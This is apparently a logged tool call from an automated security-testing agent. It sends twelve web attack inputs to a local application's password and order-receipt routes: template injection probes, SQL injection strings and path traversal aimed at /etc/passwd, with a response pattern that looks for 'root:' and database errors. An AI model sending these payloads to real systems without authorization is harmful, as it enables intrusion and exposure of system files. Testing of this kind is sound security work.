# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"对 /password/\u003cpath\u003e 与 /order/\u003cid\u003e/receipt 路径参数测 SSTI/SQLi/穿越","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":{"Cookie":"session=eyJ1c2VyX2lkIjoxMDAzMn0.aw1k4A.shJMgwm9HN1GNJ4G5UbiMarzpF0"},"max-body-size":500,"max-requests":12,"redirect-times":0,"regexp":"49|Welcome|root:|Traceback|sqlite|SQLITE","url":"http://127.0.0.1:32904{{params(path)}}","variables":{"path":["/password/%7B%7B7*7%7D%7D","/password/test%27","/password/..%2F..%2Fetc%2Fpasswd","/password/admin","/order/300123%27/receipt","/order/300123%20OR%201%3D1/receipt","/order/%7B%7B7*7%7D%7D/receipt","/order/300123/receipt%3Fid=1","/order/..%2F..%2Fetc%2Fpasswd/receipt","/order/300123/receipt/","/order/300123/receipt/..%2F..2Fetc%2Fpasswd","/password/test%22"]}},"identifier":"inject_path_params"}
```

